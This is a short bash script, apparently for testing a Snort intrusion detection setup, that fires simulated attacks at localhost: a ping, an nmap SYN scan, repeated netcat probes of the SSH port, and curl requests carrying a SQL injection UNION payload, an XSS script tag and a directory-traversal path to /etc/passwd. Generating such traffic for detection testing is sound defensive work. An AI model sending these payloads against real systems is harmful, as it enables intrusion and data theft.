#!/bin/bash
# Attack simulation script (sirf localhost pe)
TARGET=127.0.0.1

echo "[*] Starting test web server on port 8000..."
python3 -m http.server 8000 > /dev/null 2>&1 &
WEB_PID=$!
sleep 2

echo "[1] ICMP Ping..."
ping -c 4 $TARGET

echo "[2] Port Scan (nmap SYN scan)..."
sudo nmap -sS -p 1-200 $TARGET

echo "[3] SSH Brute Force simulation (10 attempts)..."
for i in $(seq 1 10); do nc -z -w1 $TARGET 22; done

echo "[4] SQL Injection..."
curl -s "http://$TARGET:8000/login?id=1%20UNION%20SELECT%20username,password%20FROM%20users" > /dev/null

echo "[5] XSS..."
curl -s "http://$TARGET:8000/search?q=%3Cscript%3Ealert(1)%3C/script%3E" > /dev/null

echo "[6] Directory Traversal..."
curl -s --path-as-is "http://$TARGET:8000/../../../../etc/passwd" > /dev/null

kill $WEB_PID
echo "[+] All attacks done. Check Snort terminal."
